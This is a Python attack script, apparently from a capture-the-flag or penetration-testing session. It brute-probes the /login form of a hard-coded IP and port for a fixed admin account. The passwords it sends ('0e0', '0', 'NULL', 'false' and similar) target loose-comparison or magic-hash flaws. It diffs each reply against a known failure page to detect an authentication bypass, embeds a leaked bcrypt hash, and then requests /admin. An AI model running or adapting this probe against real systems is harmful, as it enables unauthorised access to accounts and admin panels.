# -*- coding: utf-8 -*-
"""Focus: login responses that differ from the 22018 failure body."""
import re, difflib, time, requests, urllib3
urllib3.disable_warnings()
BASE = "http://110.42.47.164:32092"
UA = {"User-Agent": "Mozilla/5.0", "Connection": "close"}
USER = "adm_7f59bf"
HASH = "$2y$10$7fPgbkMZgT04ncGAPfYxUuH1Arg1o4Vk.QQJTXiFpnI5Izc8kunMG"


def post(data):
    for i in range(3):
        try:
            return requests.post(BASE + "/login", headers=UA, data=data, timeout=25,
                                 allow_redirects=False)
        except Exception:
            time.sleep(0.6 * (i + 1))
    return None


base_get = requests.get(BASE + "/login", headers=UA, timeout=25).text
ref = post({"user_login": USER, "user_pass": "zzz"}).text
print("GET=%d  FAILREF=%d" % (len(base_get), len(ref)))


def notice(html):
    out = []
    for m in re.finditer(r"<p\b[^>]*>(.*?)</p>", html, re.S):
        t = " ".join(re.sub(r"<[^>]+>", "", m.group(1)).split())
        if t:
            out.append(t)
    return out


tests = ["0", "-0", "0e0", "0e12345", "0.0", "00", "+0", "0 ", " 0", "0.0e0",
         "0e999999999", "1e-999", "NULL", "null", "false", "0x0", "0b0"]
for p in tests:
    r = post({"user_login": USER, "user_pass": p})
    if r is None:
        print("%-14r CONN" % p); continue
    print("%-14r %s len=%-6d cookie=%r notice=%s" % (
        p, r.status_code, len(r.text), r.headers.get("Set-Cookie"), notice(r.text)[:2]))
    if len(r.text) != len(ref):
        sm = difflib.SequenceMatcher(None, ref, r.text, autojunk=False)
        for tag, i1, i2, j1, j2 in sm.get_opcodes():
            if tag != "equal":
                print("     %-8s ref=%r -> new=%r" % (tag, ref[i1:i2][:160], r.text[j1:j2][:160]))

print()
print("=== same for unknown user with these passes")
for p in ["0", "0e0"]:
    r = post({"user_login": "nouser_zzz", "user_pass": p})
    print("%-8r %s len=%d notice=%s" % (p, r.status_code, len(r.text), notice(r.text)[:2]))

print()
print("=== what is at the *success* path? /admin with a cookie-less request")
r = requests.get(BASE + "/admin", headers=UA, timeout=25)
print(r.status_code, len(r.text), notice(r.text)[:3])
